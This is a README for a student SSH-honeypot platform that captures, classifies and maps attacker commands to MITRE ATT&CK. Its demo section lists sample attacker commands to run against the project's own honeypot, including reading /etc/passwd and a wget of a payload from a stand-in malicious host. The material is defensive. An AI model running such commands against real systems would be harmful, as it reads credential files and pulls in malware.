# CyberShield AI

**An SSH Honeypot-Based Threat Intelligence and Attack Analysis Platform**

CyberShield AI captures real SSH attacks using a Cowrie honeypot, automatically
collects and parses the attack logs, classifies each attacker command using
machine learning, maps attacker actions to the MITRE ATT&CK framework, enriches
attacker IPs with global threat intelligence, and presents everything on a live
web dashboard with exportable reports.

---

## Table of Contents
1. [Overview](#overview)
2. [Key Features](#key-features)
3. [Architecture](#architecture)
4. [Technology Stack](#technology-stack)
5. [Project Structure](#project-structure)
6. [Prerequisites](#prerequisites)
7. [Setup & Installation](#setup--installation)
8. [Configuration (.env)](#configuration-env)
9. [Running the Project](#running-the-project)
10. [How to Generate Attacks (Demo)](#how-to-generate-attacks-demo)
11. [Dashboard Pages](#dashboard-pages)
12. [Team](#team)

---

## Overview

SSH servers face constant brute-force and unauthorized login attempts, but
traditional firewalls reveal little about *how* attackers behave. Honeypots such
as Cowrie can capture this activity, but they produce thousands of raw JSON log
lines that are difficult to read and analyse by hand. CyberShield AI solves this
by unifying capture, automated analysis, and threat intelligence into a single
platform.

## Key Features

- **SSH Honeypot Capture** — a Cowrie honeypot records every login attempt,
  credential tried, and command executed by attackers.
- **Automated Log Ingestion** — the application downloads the honeypot log over
  SFTP every 5 seconds, parses new events, and stores them in a MySQL database.
- **Machine Learning Classification** — a Random Forest model (with TF-IDF
  features) classifies each command into one of six intents: Reconnaissance,
  Malware Drop & Execution, Privilege Escalation, Persistence, Interactive
  Shell, and Normal Activity.
- **MITRE ATT&CK Mapping** — attacker actions are mapped to standard MITRE
  ATT&CK technique IDs (e.g. T1110 Brute Force, T1105 Ingress Tool Transfer).
- **Threat Intelligence** — attacker IPs are enriched with reputation data from
  AbuseIPDB (abuse confidence score, country, ISP, report count).
- **Live Dashboard** — real-time metrics, attack logs, ML analysis, MITRE
  mapping, and threat intelligence.
- **Reports** — export captured data as PDF and CSV.

## Architecture

```
Attacker (Kali)
      |  SSH brute-force
      v
Cowrie Honeypot (Ubuntu VM)  --->  writes cowrie.json log
      |
      |  SFTP sync every 5s
      v
Flask Application (Windows)
      |  parse & extract fields
      v
MySQL Database
      |
      |  enrichment
      v
+------------------------+   +--------------------+   +----------------------+
|  ML Intent (Random     |   |  MITRE ATT&CK      |   |  AbuseIPDB Threat    |
|  Forest + TF-IDF)      |   |  Technique Mapping |   |  Intelligence        |
+------------------------+   +--------------------+   +----------------------+
      |
      v
Web Dashboard  --->  PDF / CSV Reports
```

## Technology Stack

| Layer            | Technology                                   |
|------------------|----------------------------------------------|
| Honeypot         | Cowrie (SSH/Telnet honeypot)                 |
| Backend          | Python, Flask                                |
| Database         | MySQL (SQLAlchemy ORM, PyMySQL)              |
| Scheduling       | APScheduler (5-second ingestion job)         |
| Log Transfer     | Paramiko (SFTP)                              |
| Machine Learning | scikit-learn (Random Forest, TF-IDF)         |
| Threat Intel     | AbuseIPDB API                                |
| Reporting        | ReportLab (PDF), CSV export                  |
| Frontend         | HTML, CSS, JavaScript (Jinja2 templates)     |

## Project Structure

```
CyberShieldAI/
├── app.py                 # Main Flask application & routes
├── config.py              # Configuration loader
├── requirements.txt       # Python dependencies
├── .env                   # Environment variables (secrets - not for sharing)
├── reset_logs.py          # Utility to reset/clear captured logs
├── README.md              # This file
├── ml/
│   └── train_model.py     # Trains the Random Forest classifier
├── templates/             # HTML pages
│   ├── base.html
│   ├── login.html
│   ├── register.html
│   ├── dashboard.html
│   ├── attack_logs.html
│   ├── ml_analysis.html
│   ├── mitre.html
│   ├── threat_intelligence.html
│   ├── reports.html
│   └── settings.html
└── static/                # CSS, JS, images
```

## Prerequisites

- **Python 3.10+**
- **MySQL Server** (running locally)
- **An Ubuntu VM running Cowrie** (the honeypot)
- *(Optional)* A **Kali VM** to launch demonstration attacks
- An **AbuseIPDB API key** (free tier) for the threat-intelligence feature

## Setup & Installation

1. **Clone / extract** the project folder.

2. **Create and activate a virtual environment:**
   ```bash
   python -m venv venv
   # Windows
   .\venv\Scripts\activate
   # Linux / macOS
   source venv/bin/activate
   ```

3. **Install dependencies:**
   ```bash
   pip install -r requirements.txt
   ```

4. **Create the MySQL database** (the app creates tables automatically on first
   run; create an empty database and set its name in `.env`).

5. **Configure the `.env` file** (see below).

6. **Train the ML model** (one-time):
   ```bash
   python ml/train_model.py
   ```

## Configuration (.env)

Create a `.env` file in the project root. Replace the placeholder values with
your own — **do not commit real credentials.**

```env
SECRET_KEY=your_random_secret_string
ABUSEIPDB_API_KEY=your_abuseipdb_api_key

# Real-SSH connection used to SFTP the Cowrie log from the Ubuntu VM
SSH_HOST=127.0.0.1
SSH_PORT=2223
SSH_USER=your_ubuntu_username
SSH_PASSWORD=your_ubuntu_password
COWRIE_REMOTE_LOG_PATH=/home/<user>/cowrie/var/log/cowrie/cowrie.json

# Cowrie honeypot listener (attack target)
COWRIE_HOST=127.0.0.1
COWRIE_PORT=2222

# Local folder where the synced log copy is stored
COWRIE_LOG_DIR=C:\path\to\CowrieLogs
```

> **Security note:** The `.env` file contains secrets. Keep it private and do
> not upload real passwords or API keys to any public location.

## Running the Project

1. **Start MySQL** (as a service).

2. **Start the Cowrie honeypot** on the Ubuntu VM:
   ```bash
   cd ~/cowrie
   source cowrie-env/bin/activate
   cowrie start
   cowrie status
   ```

3. **Start the Flask application** on the host machine:
   ```bash
   .\venv\Scripts\python.exe app.py
   ```

4. **Open the dashboard** in a browser:
   ```
   http://127.0.0.1:5000
   ```
   Register / log in, and the dashboard will display captured attacks. The app
   syncs new honeypot activity automatically every 5 seconds.

## How to Generate Attacks (Demo)

From an attacker machine (e.g. Kali) on the same network as the honeypot:

```bash
ssh admin@<honeypot-ip> -p 2222
```

Accept the host key, enter any password (the honeypot allows it), then run a few
commands to produce a realistic attack trace:

```bash
whoami
uname -a
ls -la
cat /etc/passwd
ps aux
wget http://malicious-example.com/payload.sh
exit
```

The captured session will appear on the dashboard within a few seconds, with ML
intent classification and MITRE ATT&CK mapping applied automatically.

## Dashboard Pages

| Page                 | What it shows                                                        |
|----------------------|----------------------------------------------------------------------|
| Dashboard Overview   | Summary metrics and a real-time attack-trend chart                   |
| Attack Logs          | Detailed table of every captured session (IP, credentials, commands)|
| ML Analysis          | Each command classified into an attacker intent                      |
| MITRE ATT&CK         | Attacker actions mapped to standard technique IDs                    |
| Threat Intelligence  | Attacker IP reputation via AbuseIPDB                                 |
| Reports              | Export captured data as PDF / CSV                                    |
| Settings             | System status, API key, ML model state, sync/ingestion health        |

## Team

| Name              | USN            |
|-------------------|----------------|
| Anjana S          | 1RUA24CSE0056  |
| Rachitha Prabhu   | 1RUA24CSE0350  |
| Khushi Yoganand   | 1RUA24CSE0202  |

**Project Guide:** Dr. Basavaraj Patil, Assistant Professor,
School of Computer Science and Engineering, RV University, Bengaluru.

---

*Developed as part of the Summer Internship, B.Tech (Hons) Computer Science and
Engineering, RV University.*
